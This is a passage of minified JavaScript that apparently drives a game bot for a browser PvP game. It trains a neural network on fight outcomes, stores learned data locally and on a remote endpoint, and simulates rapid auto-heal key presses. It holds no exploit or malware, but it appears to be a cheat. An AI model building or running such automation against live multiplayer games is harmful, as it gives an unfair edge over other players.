        if (b1 > BOT_NN_GRAD_CLIP) b1 = BOT_NN_GRAD_CLIP; else if (b1 < -BOT_NN_GRAD_CLIP) b1 = -BOT_NN_GRAD_CLIP;
        $.d1[N] = b1
    }
    for (let N = 0; N < W; N++) {
        let O = G[N];
        $.vB4[N] = $.vB4[N] * BOT_NN_MOMENTUM + O * (1 - BOT_NN_MOMENTUM);
        $.b4[N] -= BOT_NN_LR * $.vB4[N];
        let b0 = N * B;
        for (let b1 = 0; b1 < B; b1++) {
            let b2 = b0 + b1, b3 = O * $.a3[b1] + BOT_NN_L2 * $.w4[b2];
            if (b3 > BOT_NN_GRAD_CLIP) b3 = BOT_NN_GRAD_CLIP; else if (b3 < -BOT_NN_GRAD_CLIP) b3 = -BOT_NN_GRAD_CLIP;
            $.vW4[b2] = $.vW4[b2] * BOT_NN_MOMENTUM + b3 * (1 - BOT_NN_MOMENTUM);
            $.w4[b2] -= BOT_NN_LR * $.vW4[b2]
        }
    }
    for (let N = 0; N < B; N++) {
        let O = $.d3[N];
        $.vB3[N] = $.vB3[N] * BOT_NN_MOMENTUM + O * (1 - BOT_NN_MOMENTUM);
        $.b3[N] -= BOT_NN_LR * $.vB3[N];
        let b0 = N * K;
        for (let b1 = 0; b1 < K; b1++) {
            let b2 = b0 + b1, b3 = O * $.a2[b1] + BOT_NN_L2 * $.w3[b2];
            if (b3 > BOT_NN_GRAD_CLIP) b3 = BOT_NN_GRAD_CLIP; else if (b3 < -BOT_NN_GRAD_CLIP) b3 = -BOT_NN_GRAD_CLIP;
            $.vW3[b2] = $.vW3[b2] * BOT_NN_MOMENTUM + b3 * (1 - BOT_NN_MOMENTUM);
            $.w3[b2] -= BOT_NN_LR * $.vW3[b2]
        }
    }
    for (let N = 0; N < K; N++) {
        let O = $.d2[N];
        $.vB2[N] = $.vB2[N] * BOT_NN_MOMENTUM + O * (1 - BOT_NN_MOMENTUM);
        $.b2[N] -= BOT_NN_LR * $.vB2[N];
        let b0 = N * q;
        for (let b1 = 0; b1 < q; b1++) {
            let b2 = b0 + b1, b3 = O * $.a1[b1] + BOT_NN_L2 * $.w2[b2];
            if (b3 > BOT_NN_GRAD_CLIP) b3 = BOT_NN_GRAD_CLIP; else if (b3 < -BOT_NN_GRAD_CLIP) b3 = -BOT_NN_GRAD_CLIP;
            $.vW2[b2] = $.vW2[b2] * BOT_NN_MOMENTUM + b3 * (1 - BOT_NN_MOMENTUM);
            $.w2[b2] -= BOT_NN_LR * $.vW2[b2]
        }
    }
    for (let N = 0; N < q; N++) {
        let O = $.d1[N];
        $.vB1[N] = $.vB1[N] * BOT_NN_MOMENTUM + O * (1 - BOT_NN_MOMENTUM);
        $.b1[N] -= BOT_NN_LR * $.vB1[N];
        let b0 = N * BOT_NN_INPUT_SIZE;
        for (let b1 = 0; b1 < BOT_NN_INPUT_SIZE; b1++) {
            let b2 = b0 + b1, b3 = O * Q[b1] + BOT_NN_L2 * $.w1[b2];
            if (b3 > BOT_NN_GRAD_CLIP) b3 = BOT_NN_GRAD_CLIP; else if (b3 < -BOT_NN_GRAD_CLIP) b3 = -BOT_NN_GRAD_CLIP;
            $.vW1[b2] = $.vW1[b2] * BOT_NN_MOMENTUM + b3 * (1 - BOT_NN_MOMENTUM);
            $.w1[b2] -= BOT_NN_LR * $.vW1[b2]
        }
    }
    $.trainCount = Math.max(0, ($.trainCount | 0) + 1), $.lastTrainAt = Date.now();
    botNNEvalCacheKey = "", botNNEvalCache = null, botNNDirty = !0, botNNSerializedCache = null;
    if (!Number.isFinite(botMemoryUpdatedAt) || botMemoryUpdatedAt <= 0) botMemoryUpdatedAt = $.lastTrainAt; else botMemoryUpdatedAt = Math.max(botMemoryUpdatedAt, $.lastTrainAt);
    return !0
}

function botNNTrainFromActionOutcome(Q, J, Y = "none", $ = "none", H = 0, F = "none") {
    let G = botNormalizeFightAction(Y), q = BOT_NN_ACTION_INDEX[G];
    if (q === void 0) return;
    botNNRememberContext($ && $ !== "none" ? $ : "pvp", F && F !== "none" ? F : "none", G);
    let K = botNNClampSigned((Number(H) || 0) / 24), B = $ && $ !== "none" ? $ : "pvp",
        W = botNNBuildInput(J, Q, B, F && F !== "none" ? F : "none", {phase: "action"}), M = Object.create(null),
        N = A ? Math.max(0, Math.min(1, A.health || 1)) : 1;
    M[BOT_NN_ACTION_OFFSET + q] = K;
    M[0] = botNNClampSigned(-K * .74 + Math.max(0, .5 - N) * 1.25);
    if (botPlan && BOT_NN_PLAN_INDEX[botPlan] !== void 0) M[BOT_NN_PLAN_OFFSET + BOT_NN_PLAN_INDEX[botPlan]] = K * .5;
    botNNTrainFromTargets(W, M, .55 + Math.abs(K) * 1.35)
}

function botNNTrainFromFightOutcome(J, Q, Y = "none", $ = "none", H0 = "none", F = 0, G = 0, q = 0) {
    botNNRememberContext(Y && Y !== "none" ? Y : "pvp", H0 && H0 !== "none" ? H0 : "none", $);
    let K = botNNClampSigned((Number(F) || 0) * 55), B = Y && Y !== "none" ? Y : "pvp",
        W = botNNBuildInput(J, Q, B, H0 && H0 !== "none" ? H0 : "none", {phase: "fight"}), M = Object.create(null),
        N = botNormalizeFightAction($), O = BOT_NN_ACTION_INDEX[N];
    if (O !== void 0) M[BOT_NN_ACTION_OFFSET + O] = K;
    if (botPlan && BOT_NN_PLAN_INDEX[botPlan] !== void 0) M[BOT_NN_PLAN_OFFSET + BOT_NN_PLAN_INDEX[botPlan]] = K * .82;
    let b0 = Number(q) || 0, b1 = Number(G) || 0, b2 = A ? Math.max(0, Math.min(1, A.health || 1)) : 1;
    M[0] = botNNClampSigned((b0 - b1) * 16 + Math.max(0, .55 - b2) * 1.15 + Math.max(0, -K) * .45);
    botNNTrainFromTargets(W, M, .4 + Math.abs(K) * 1.1 + Math.max(0, b0) * 9)
}

function botRecordPvpAction(Q, J = "none", Y = "none", $ = null) {
    if (!A) return;
    let H = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction(H)) return;
    let F = Y && Y !== "none" ? Y : "pvp", G = $ && $.target && $.target.id !== void 0 ? $.target.id : -1,
        q = Math.max(0, Math.min(1, A.health || 1)), K = G !== -1 ? botEnemyById(G) : null,
        B = K && K.target ? Math.max(0, Math.min(1, K.target.health || 1)) : $ && $.target ? Math.max(0, Math.min(1, $.target.health || 1)) : 1,
        W = H + "|" + F + "|" + G,
        M0 = botMinimaxLastDecision && Q - botMinimaxLastDecisionAt <= 180 && botNormalizeFightAction(botMinimaxLastDecision.action) === H ? botMinimaxLastDecision : null;
    if (W === botActionLastRecordKey && Q - botActionLastRecordAt < 120) return;
    if (Q - botActionLastRecordAt < 45) return;
    botActionLastRecordAt = Q, botActionLastRecordKey = W;
    let M = H === "trap" ? 1100 : H === "spike" ? 620 : H === "boost" ? 700 : H === "heal" || H === "food" ? 560 : H === "evade" ? 460 : 540;
    botActionPending.push({
        at: Q,
        resolveAt: Q + M,
        action: H,
        context: F,
        targetId: G,
        selfHp: q,
        enemyHp: B,
        mmStateKey: M0 && M0.stateKey ? M0.stateKey : "",
        mmContext: M0 && M0.context ? M0.context : F,
        mmStyle: M0 && M0.style ? M0.style : "none",
        mmDepth: M0 && Number.isFinite(M0.depth) ? M0.depth : 0,
        mmScore: M0 && Number.isFinite(M0.score) ? M0.score : 0,
        tdHint: M0 && Number.isFinite(M0.tdHint) ? M0.tdHint : 0
    });
    if (botActionPending.length > BOT_ACTION_PENDING_MAX) botActionPending.splice(0, botActionPending.length - BOT_ACTION_PENDING_MAX)
}

function botEvaluatePvpActions(Q) {
    if (!A || !botActionPending || botActionPending.length === 0) return;
    let J = !1, Y = [];
    for (let $ = 0; $ < botActionPending.length; $++) {
        let H = botActionPending[$];
        if (!H) continue;
        if (Q < (H.resolveAt || 0)) {
            Y.push(H);
            continue
        }
        let F = botNormalizeFightAction(H.action || "none");
        if (!botIsLearnablePvpAction(F)) continue;
        let G = Math.max(0, Math.min(1, H.selfHp || 1)), q = Math.max(0, Math.min(1, A.health || 1)),
            K = Math.max(0, G - q), B = Math.max(0, q - G), W = H.targetId !== void 0 && H.targetId >= 0 ? botEnemyById(H.targetId) : null,
            M = W && W.target ? Math.max(0, Math.min(1, W.target.health || 1)) : Math.max(0, Math.min(1, H.enemyHp || 1)),
            N = Math.max(0, Math.min(1, H.enemyHp || 1)), O = Math.max(0, N - M), b0 = 0;
        if (F === "heal" || F === "food") b0 = B * 190 - K * 120;
        else if (F === "evade") b0 = K < .008 ? 4 + B * 60 : -(K * 180) + B * 36;
        else b0 = O * 190 - K * 160;
        if (q <= .03) b0 -= 14;
        if ((F === "trap" || F === "spike") && O < .004 && K > .01) b0 -= 4;
        if (F === "boost" && O < .003 && K > .012) b0 -= 5;
        if (F === "sword" && O > .012 && K < .01) b0 += 3;
        let b3 = Math.max(0, botContinuousDamageAccum * (1 + Math.min(1.6, botContinuousDamageStreak * .07)));
        if (F !== "heal" && F !== "food" && F !== "evade") {
            if (b3 > .018 && O > .006) b0 += Math.min(7, b3 * 62);
            else if (b3 < .007 && O < .003 && K > .008) b0 -= 2.2
        }
        b0 = Math.max(-24, Math.min(24, b0));
        botNNTrainFromActionOutcome(Q, W, F, H.context && H.context !== "none" ? H.context : "pvp", b0);
        if (botMinimaxTrainFromOutcome(H, F, b0, W, Q)) J = !0;
        if (botAdjustActionMemory("pvp|a:" + F, b0, Q)) J = !0;
        let b1 = H.context && H.context !== "none" ? H.context + "|a:" + F : "";
        if (b1 && botAdjustActionMemory(b1, b0 * 1.08, Q)) J = !0;
        let b1d = H.context && H.context !== "none" ? H.context + "|dps" : "", b1c = H.context && H.context !== "none" ? H.context + "|chain" : "";
        if (b1d && O > .008 && botAdjustUtilityLearn(b1d, 1, Math.max(.9, 1 + O * 44 + b3 * 26))) J = !0;
        if (b1c && b3 > .02 && O > .004 && botAdjustUtilityLearn(b1c, 1, Math.max(.9, 1 + b3 * 20))) J = !0;
        let b2 = 0;
        if (b0 > 1.4) b2 = 1;
        else if (b0 < -1.4) b2 = -1;
        if (b2 !== 0 && b1 && botAdjustUtilityLearn(b1, b2, Math.max(.8, Math.min(4.8, .9 + Math.abs(b0) * .18)))) J = !0
    }
    botActionPending = Y;
    if (J && Q - botLastMemorySaveAt > 900) botSaveSpikeMemory()
}

function botLoadLocalMemory() {
    let J = [BOT_MEMORY_KEY];
    for (let Y = 0; Y < BOT_MEMORY_FALLBACK_KEYS.length; Y++) J.push(BOT_MEMORY_FALLBACK_KEYS[Y]);
    for (let Y = 0; Y < J.length; Y++) {
        let $ = J[Y], H = null;
        try {
            H = localStorage.getItem($)
        } catch (F) {
            H = null
        }
        if (!H) continue;
        try {
            let F = JSON.parse(H);
            if (!F || typeof F !== "object" || Array.isArray(F)) continue;
            botApplySpikeMemory(F);
            if ($ !== BOT_MEMORY_KEY) try {
                localStorage.setItem(BOT_MEMORY_KEY, H)
            } catch (G) {
            }
            return !0
        } catch (F) {
        }
    }
    return !1
}

function botFinalizeMemoryBoot() {
    if (botMemoryBootFinalized) return;
    botMemoryBootFinalized = !0;
    let J = !1;
    if (botStatBump("sessions", 1)) J = !0;
    let Q = !1;
    try {
        Q = !!localStorage.getItem(BOT_MEMORY_KEY)
    } catch (Y) {
        Q = !1
    }
    if (!Q) J = !0;
    if (J) botSaveSpikeMemory()
}

function botCurrentSpikeMemoryPayload() {
    return {
        memorySchema: 5,
        updatedAt: botMemoryUpdatedAt,
        learn: botSpikeLearn,
        step: botTrapSpikeStep % 12,
        trapLearn: botTrapLearn,
        combatLearn: botCombatLearn,
        healLearn: botHealLearn,
        dangerLearn: botDangerLearn,
        boostSpikeLearn: botBoostSpikeLearn,
        musketAimLearn: botMusketAimLearn,
        dangerTypeLearn: botDangerTypeLearn,
        trapBreakLearn: botTrapBreakLearn,
        eyeLearn: botEyeLearn,
        utilityLearn: botUtilityLearn,
        utilitySeen: botUtilitySeen,
        fightOutcomeEma: botFightOutcomeEma,
        contDamageLearn: botContinuousDamageLearn,
        enemySkill: botEnemySkill,
        enemyStyleLearn: botEnemyStyleLearn,
        enemyStyleSeen: botEnemyStyleSeen,
        deathStepLearn: botDeathStepLearn,
        deathStepSeen: botDeathStepSeen,
        actionMemory: botActionMemory,
        minimaxMemory: botMinimaxMemory,
        minimaxSeen: botMinimaxSeen,
        learnStats: botLearnStats,
        nnModel: botNNSerializeCompact()
    }
}

function botApplySpikeMemory(J) {
    if (!J || typeof J !== "object") return;
    if (typeof J.updatedAt === "number" && Number.isFinite(J.updatedAt)) botMemoryUpdatedAt = Math.max(botMemoryUpdatedAt, J.updatedAt);
    if (typeof J.learn === "number") botSpikeLearn = Math.max(-24, Math.min(24, J.learn | 0));
    if (typeof J.step === "number") botTrapSpikeStep = Math.abs(J.step | 0) % 12;
    if (typeof J.trapLearn === "number") botTrapLearn = Math.max(-24, Math.min(24, J.trapLearn | 0));
    if (typeof J.combatLearn === "number") botCombatLearn = Math.max(-34, Math.min(34, J.combatLearn | 0));
    if (typeof J.healLearn === "number") botHealLearn = Math.max(-26, Math.min(26, J.healLearn | 0));
    if (typeof J.dangerLearn === "number") botDangerLearn = Math.max(0, Math.min(40, J.dangerLearn | 0));
    if (typeof J.boostSpikeLearn === "number") botBoostSpikeLearn = Math.max(0, Math.min(52, J.boostSpikeLearn | 0));
    if (typeof J.musketAimLearn === "number") botMusketAimLearn = Math.max(-24, Math.min(24, J.musketAimLearn | 0));
    if (J.dangerTypeLearn && typeof J.dangerTypeLearn === "object") for (let Q in J.dangerTypeLearn) {
        let Y = Number(J.dangerTypeLearn[Q]);
        if (!Number.isFinite(Y)) continue;
        botDangerTypeLearn[Q] = Math.max(-10, Math.min(42, Y))
    }
    if (typeof J.trapBreakLearn === "number") botTrapBreakLearn = Math.max(0, Math.min(28, J.trapBreakLearn | 0));
    if (typeof J.eyeLearn === "number") botEyeLearn = Math.max(-10, Math.min(28, Number(J.eyeLearn) || 0));
    if (J.utilityLearn && typeof J.utilityLearn === "object") for (let Q in J.utilityLearn) {
        let Y = Number(J.utilityLearn[Q]);
        if (!Number.isFinite(Y)) continue;
        botUtilityLearn[Q] = Math.max(-30, Math.min(30, Y))
    }
    if (J.utilitySeen && typeof J.utilitySeen === "object") for (let Q in J.utilitySeen) {
        let Y = Number(J.utilitySeen[Q]);
        if (!Number.isFinite(Y)) continue;
        botUtilitySeen[Q] = Math.max(0, Math.min(1800, Y))
    }
    if (typeof J.fightOutcomeEma === "number") botFightOutcomeEma = Math.max(-1, Math.min(1, J.fightOutcomeEma));
    if (typeof J.contDamageLearn === "number") botContinuousDamageLearn = Math.max(-30, Math.min(90, Number(J.contDamageLearn) || 0));
    if (J.enemySkill && typeof J.enemySkill === "object") for (let Q in J.enemySkill) {
        let Y = Number(J.enemySkill[Q]);
        if (!Number.isFinite(Y)) continue;
        let $ = Math.max(-42, Math.min(42, Y));
        if (Math.abs($) < .05) continue;
        botEnemySkill[String(Q)] = $
    }
    if (J.enemyStyleLearn && typeof J.enemyStyleLearn === "object") for (let Q in J.enemyStyleLearn) {
        let Y = Number(J.enemyStyleLearn[Q]);
        if (!Number.isFinite(Y)) continue;
        let $ = Math.max(-34, Math.min(34, Y));
        if (Math.abs($) < .03) continue;
        botEnemyStyleLearn[Q] = $
    }
    if (J.enemyStyleSeen && typeof J.enemyStyleSeen === "object") for (let Q in J.enemyStyleSeen) {
        let Y = Number(J.enemyStyleSeen[Q]);
        if (!Number.isFinite(Y)) continue;
        botEnemyStyleSeen[Q] = Math.max(0, Math.min(3000, Y))
    }
    if (J.deathStepLearn && typeof J.deathStepLearn === "object") for (let Q in J.deathStepLearn) {
        let Y = Number(J.deathStepLearn[Q]);
        if (!Number.isFinite(Y)) continue;
        let $ = Math.max(0, Math.min(140, Y));
        if ($ <= .05) continue;
        botDeathStepLearn[Q] = $
    }
    if (J.deathStepSeen && typeof J.deathStepSeen === "object") for (let Q in J.deathStepSeen) {
        let Y = Number(J.deathStepSeen[Q]);
        if (!Number.isFinite(Y)) continue;
        botDeathStepSeen[Q] = Math.max(0, Math.min(7000, Y))
    }
    if (J.actionMemory && typeof J.actionMemory === "object") botApplyActionMemory(J.actionMemory);
    if (J.minimaxMemory && typeof J.minimaxMemory === "object" && !Array.isArray(J.minimaxMemory)) for (let Q in J.minimaxMemory) {
        let Y = J.minimaxMemory[Q];
        if (!Y || typeof Y !== "object" || Array.isArray(Y)) continue;
        let $ = Math.max(-40, Math.min(40, Number(Y.score) || 0)),
            H = Math.max(0, Math.min(8000, Number(Y.seen) || 0)),
            F = Math.max(0, Math.min(6000, Number(Y.win) || 0)),
            G = Math.max(0, Math.min(6000, Number(Y.lose) || 0)),
            q = Math.max(0, Math.min(9e13, Number(Y.lastAt) || 0));
        if (Math.abs($) < .03 && H <= 0 && F <= 0 && G <= 0) continue;
        botMinimaxMemory[String(Q)] = {score: $, seen: H, win: F, lose: G, lastAt: q}
    }
    if (J.minimaxSeen && typeof J.minimaxSeen === "object" && !Array.isArray(J.minimaxSeen)) for (let Q in J.minimaxSeen) {
        let Y = Math.max(0, Math.min(8000, Number(J.minimaxSeen[Q]) || 0));
        if (Y > 0) botMinimaxSeen[String(Q)] = Y
    }
    if (J.nnModel && typeof J.nnModel === "object") try {
        botNNLoadFromPayload(J.nnModel)
    } catch (Q) {
    }
    if (J.learnStats && typeof J.learnStats === "object" && !Array.isArray(J.learnStats)) {
        let Q = J.learnStats;
        botLearnStats.sessions = botStatClamp(Q.sessions);
        botLearnStats.pvpTicks = botStatClamp(Q.pvpTicks);
        botLearnStats.fightsLogged = botStatClamp(Q.fightsLogged);
        botLearnStats.fightWinSamples = botStatClamp(Q.fightWinSamples);
        botLearnStats.fightLoseSamples = botStatClamp(Q.fightLoseSamples);
        botLearnStats.spikeSuccess = botStatClamp(Q.spikeSuccess);
        botLearnStats.spikeFail = botStatClamp(Q.spikeFail);
        botLearnStats.trapSuccess = botStatClamp(Q.trapSuccess);
        botLearnStats.trapFail = botStatClamp(Q.trapFail);
        botLearnStats.healGood = botStatClamp(Q.healGood);
        botLearnStats.healBad = botStatClamp(Q.healBad);
        botLearnStats.boostGood = botStatClamp(Q.boostGood);
        botLearnStats.boostBad = botStatClamp(Q.boostBad)
    }
    botMinimaxCache = Object.create(null), botMinimaxCacheAt = 0, botMinimaxSweepAt = 0, botMinimaxLiveEvalKey = "", botMinimaxLiveEvalAt = 0, botMinimaxLiveEvalResult = null;
    botNNEnsureReady()
}

function botMarkRemoteMemoryFailure() {
    botRemoteMemoryFailCount = Math.max(1, Math.min(50, (Number(botRemoteMemoryFailCount) || 0) + 1));
    if (!botRemoteMemoryDisabled) {
        botRemoteMemoryDisabled = !0;
        console.warn("[bot memory] remote endpoint unavailable; using local-only memory")
    }
}

function botMarkRemoteMemorySuccess() {
    botRemoteMemoryFailCount = 0;
    botRemoteMemoryDisabled = !1
}

function botQueueRemoteMemorySync() {
    if (!botRemoteMemoryEnabled || botRemoteMemoryDisabled || !window.fetch || botRemoteMemorySyncInFlight) return;
    let J = Date.now();
    if (J - botRemoteMemoryLastAttemptAt < 1200) return;
    botRemoteMemorySyncInFlight = !0, botRemoteMemoryLastAttemptAt = J;
    fetch(BOT_MEMORY_API_URL, {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify(botCurrentSpikeMemoryPayload())
    }).then((J) => {
        if (!J || !J.ok) throw Error("remote memory sync failed");
        botMarkRemoteMemorySuccess()
    }).catch(() => {
        botMarkRemoteMemoryFailure()
    }).finally(() => {
        botRemoteMemorySyncInFlight = !1
    })
}

function botLoadRemoteMemory() {
    if (!botRemoteMemoryEnabled || botRemoteMemoryDisabled || !window.fetch || botRemoteMemoryLoadTried) return;
    botRemoteMemoryLoadTried = !0;
    fetch(BOT_MEMORY_API_URL, {cache: "no-store"}).then((J) => {
        if (!J.ok) throw Error("memory unavailable");
        return J.json()
    }).then((J) => {
        botMarkRemoteMemorySuccess();
        if (!J || typeof J !== "object") return;
        let Q = typeof J.updatedAt === "number" && Number.isFinite(J.updatedAt) ? J.updatedAt : 0, Y = Number(botMemoryUpdatedAt) || 0;
        if (Y > 0 && (Q <= 0 || Q + 150 < Y)) {
            botQueueRemoteMemorySync();
            return
        }
        botApplySpikeMemory(J), botSaveSpikeMemory(!0);
        console.log("[bot memory] remote profile applied", "spike=" + botSpikeLearn, "trap=" + botTrapLearn, "combat=" + botCombatLearn, "boost=" + botBoostSpikeLearn)
    }).catch(() => {
        botMarkRemoteMemoryFailure()
    }).finally(() => {
        botFinalizeMemoryBoot()
    })
}

function botHasNonDefaultMemory() {
    if (botSpikeLearn !== 0 || botTrapLearn !== 0 || botCombatLearn !== 0 || botHealLearn !== 0 || botDangerLearn !== 0 || botBoostSpikeLearn !== 0 || botMusketAimLearn !== 0 || botTrapBreakLearn !== 0 || botEyeLearn !== 0 || botContinuousDamageLearn !== 0) return !0;
    if (Math.abs(botFightOutcomeEma) > .001) return !0;
    if (Object.keys(botDangerTypeLearn).length > 0 || Object.keys(botUtilityLearn).length > 0 || Object.keys(botUtilitySeen).length > 0 || Object.keys(botEnemySkill).length > 0 || Object.keys(botEnemyStyleLearn).length > 0 || Object.keys(botEnemyStyleSeen).length > 0 || Object.keys(botDeathStepLearn).length > 0 || Object.keys(botDeathStepSeen).length > 0 || Object.keys(botActionMemory).length > 0 || Object.keys(botMinimaxMemory).length > 0 || Object.keys(botMinimaxSeen).length > 0) return !0;
    if (botLearnStats.sessions > 0 || botLearnStats.pvpTicks > 0 || botLearnStats.fightsLogged > 0 || botLearnStats.fightWinSamples > 0 || botLearnStats.fightLoseSamples > 0 || botLearnStats.spikeSuccess > 0 || botLearnStats.spikeFail > 0 || botLearnStats.trapSuccess > 0 || botLearnStats.trapFail > 0 || botLearnStats.healGood > 0 || botLearnStats.healBad > 0 || botLearnStats.boostGood > 0 || botLearnStats.boostBad > 0) return !0;
    return !1
}

try {
    botLoadedLocalMemory = botLoadLocalMemory()
} catch (J) {
}
if (botMemoryUpdatedAt <= 0 && botHasNonDefaultMemory()) botMemoryUpdatedAt = Date.now();
console.log("[bot memory] local profile", "spike=" + botSpikeLearn, "trap=" + botTrapLearn, "combat=" + botCombatLearn, "boost=" + botBoostSpikeLearn, "fights=" + botLearnStats.fightsLogged, "pvpTicks=" + botLearnStats.pvpTicks);
setTimeout(botLoadRemoteMemory, 20);
setTimeout(botFinalizeMemoryBoot, botRemoteMemoryEnabled ? 6000 : 80);
botNNEnsureReady();
botNNTrainFromSelfLearning(Date.now(), botNearestPvpTarget(), "pvp", "none", !0);

function botSaveSpikeMemory(J = !1) {
    try {
        botNNTrainFromSelfLearning(Date.now(), botNearestPvpTarget(), botNNLastContext || "pvp", botNNLastStyle || "none", !!J)
    } catch (Q) {
    }
    try {
        if (!J || !Number.isFinite(botMemoryUpdatedAt) || botMemoryUpdatedAt <= 0) botMemoryUpdatedAt = Date.now();
        localStorage.setItem(BOT_MEMORY_KEY, JSON.stringify(botCurrentSpikeMemoryPayload())), botLastMemorySaveAt = Date.now()
    } catch (J) {
    }
    if (!J) botQueueRemoteMemorySync()
}

function botHealHoldLimit() {
    if (!A) return 520;
    let Q = A.health || 1, J = botNearestPvpTarget(), Y = !!(J && J.dist < 360), $ = Date.now(),
        H = $ - botDangerLastDamageAt < 260 || $ - autoHealLastDamageAt < 260,
        F = J && J.target && J.target.item ? J.target.item.name || "" : "",
        G = !!(F.includes("Musket") || F.includes("Sniper") || F.includes("Gunner"));
    if (Q < .36) return Y || H || G ? 1220 : 1020;
    if (Q < .56) return Y || H || G ? 1040 : 900;
    if (Q < .74) return Y || H || G ? 900 : 760;
    return Y || H || G ? 740 : 560
}

function botHealPulseInterval(Q = Date.now(), J = null, Y = !1) {
    if (!A) return 24;
    let $ = A.health || 1, H = J && J.target ? J : botNearestPvpTarget(), F = Y || !!(H && H.dist < 520),
        G = Q - botDangerLastDamageAt < 260 || Q - autoHealLastDamageAt < 260, q = Q < autoHealBurstUntil || Q < botForceHealUntil,
        K = H && H.target && H.target.item ? H.target.item.name || "" : "",
        B = !!(K.includes("Musket") || K.includes("Sniper") || K.includes("Gunner")),
        W = Math.max(0, Math.min(2, Math.floor(Math.max(0, botHealLearn) * .08)));
    let M;
    if ($ < .28) M = G || q ? 1 : F ? 2 : 3;
    else if ($ < .42) M = G || q ? 1 : F || B ? 2 : 3;
    else if ($ < .56) M = G || q ? 1 : F || B ? 2 : 4;
    else if ($ < .72) M = G || q ? 2 : F || B ? 3 : 5;
    else if ($ < .88) M = G || q ? 3 : F || B ? 5 : 8;
    else M = F || B ? 9 : 13;
    if (B && $ < .9) M--;
    if (q && $ < .82) M--;
    M -= W;
    return Math.max(1, M)
}

function botSendHealPulses(J = 1) {
    let Q = !!l.Space;
    for (let Y = 0; Y < J; Y++) l.Space = !0, nJ(), l.Space = !1, nJ();
    l.Space = Q, nJ()
}

function u8(J = !1) {
    if (!A || !MY) return;
    let Q = Date.now(), Y = A.health || 1;
    if (!Number.isFinite(autoHealLastHealth) || autoHealLastHealth <= 0) autoHealLastHealth = Y;
    let $ = Math.max(0, autoHealLastHealth - Y);
    if ($ > 0.008) {
        autoHealLastDamageAt = Q;
        botDangerLastDamageAt = Q;
        if ($ > 0.12) autoHealBurstUntil = Math.max(autoHealBurstUntil, Q + 900); else if ($ > 0.08) autoHealBurstUntil = Math.max(autoHealBurstUntil, Q + 620); else if ($ > 0.06) autoHealBurstUntil = Math.max(autoHealBurstUntil, Q + 420)
    }
    if (Y >= .995 && Q - autoHealLastDamageAt > 420) autoHealBurstUntil = 0;
    autoHealLastHealth = Y;
    botLearnFromHeal(Q);
    if (Y >= 1) {
        if (A.item && A.item.isFood) {
            if (P8 !== null) x5(P8); else e6(sY.Digit2), botSelectPreferredSword()
        } else if (P8 !== null && A.item && A.item.id !== P8) x5(P8);
        botFoodHoldSince = 0;
        botForceHealUntil = 0;
        P8 = null;
        return
    }
    if (UQ <= 0) {
        botForceHealUntil = 0;
        return
    }
    let H = botNearestPvpTarget(), F = !!(H && H.dist < 520), G = Q - autoHealLastDamageAt < 260,
        q = Q - botDangerLastDamageAt < 260, K = Q < autoHealBurstUntil, B0 = H && H.target && H.target.item ? H.target.item.name || "" : "",
        W0 = !!(B0.includes("Musket") || B0.includes("Sniper") || B0.includes("Gunner") || B0.includes("Bat")),
        M0 = $ > .19 ? 3 : $ > .13 ? 2 : $ > .08 ? 1 : 0, B = F || G || q || K || W0 || M0 > 0;
    if (!J) {
        let W = Math.max(1, botHealPulseInterval(Q, H, B) - (K ? 2 : 0) - M0 - (W0 ? 1 : 0) - (Y < .5 ? 1 : 0));
        if (Q - botLastHealPulseAt < W) return;
        botLastHealPulseAt = Q
    }
    if (A.item && A.item.isFood) {
        let W = botHealHoldLimit(), M = B ? .995 : .985;
        if (W0 && Y < .9) M = .998;
        if (!botFoodHoldSince) botFoodHoldSince = Q; else if (Q - botFoodHoldSince > W) if ((A.health || 1) < M && UQ > 0) botFoodHoldSince = Q - Math.floor(W * .35); else {
            if (P8 !== null) x5(P8); else e6(sY.Digit2), botSelectPreferredSword();
            botFoodHoldSince = 0;
            botForceHealUntil = 0;
            return
        }
    } else botFoodHoldSince = 0;
    if (!cQ) cQ = !0, _J("Auto Attack", cQ), nJ();
    if (P8 === null && A.item && !A.item.isFood) P8 = A.item.id;
    if (Q - botLastHealActionAt > 64 || (K || M0 > 0) && Q - botLastHealActionAt > 30) {
        botLastHealActionAt = Q, botHealEvalUntil = Q + (B ? 760 : 700), botHealEvalStartHealth = Y;
        botHealEvalThreat = B
    }
    let P = Y < .28 ? 1560 : Y < .42 ? 1320 : Y < .58 ? 1080 : Y < .74 ? 820 : 620;
    if (F) P += H && H.dist < 240 ? 280 : 200;
    if (G || q) P += 280;
    if (K) P += 360;
    if (W0) P += 240;
    if (M0 > 0) P += M0 * 220;
    if (B && Y < .5) P += 120;
    botForceHealUntil = Q + P;
    botSelectItem(botPreferredFoodItem(Y, F, G || q || K));
    e6(sY.KeyQ);
    let R = 1;
    if (Y < .94) R++;
    if (Y < .82) R++;
    if (Y < .7) R++;
    if (Y < .58) R++;
    if (Y < .46) R++;
    if (Y < .34) R++;
    if (G || q || K) R++;
    if (W0 && Y < .9) R += 2;
    if (F && H && H.dist < 220) R++;
    if (M0 > 0) R += M0;
    if (Q < botForceHealUntil && Y < .9) R++;
    if (R > 10) R = 10;
    botSendHealPulses(R)
}

function L8() {
    if (E8) return;
    autoHealLastHealth = A ? A.health || 1 : 1;
    autoHealLastDamageAt = 0;
    autoHealBurstUntil = 0;
    E8 = setInterval(u8, 2)
}

function N8() {
    if (E8) clearInterval(E8), E8 = null;
    P8 = null;
    autoHealLastHealth = 1;
    autoHealLastDamageAt = 0;
    autoHealBurstUntil = 0
}

function botKeyReset() {
    l.KeyW = !1, l.KeyA = !1, l.KeyS = !1, l.KeyD = !1, l.ArrowUp = !1, l.ArrowDown = !1, l.ArrowLeft = !1, l.ArrowRight = !1, l.Space = !1, l.ShiftLeft = !1, l.ShiftRight = !1, l.mouse0 = !1
}

function botSetMove(J, Q, Y = !1, $ = null, H = null, Z = !1) {
    if (A && !Z) {
        let F = null, G = Number.POSITIVE_INFINITY, q = 84;
        for (let B = 0; B < botOwnSpikes.length; B++) {
            let W = botOwnSpikes[B];
            if (!W) continue;
            let M = A.x + J * 60 - W.x, N = A.y + Q * 60 - W.y, O = Math.hypot(M, N),
                b0 = Math.hypot(A.x - W.x, A.y - W.y), b1 = Math.min(O, b0);
            if (b1 < G) G = b1, F = W, q = 74
        }
        let K = 54 + Math.max(0, botDangerLearn) * 3;
        for (let B = 0; B < jJ.length; B++) {
            let W = jJ[B];
            if (!W || W.isDead) continue;
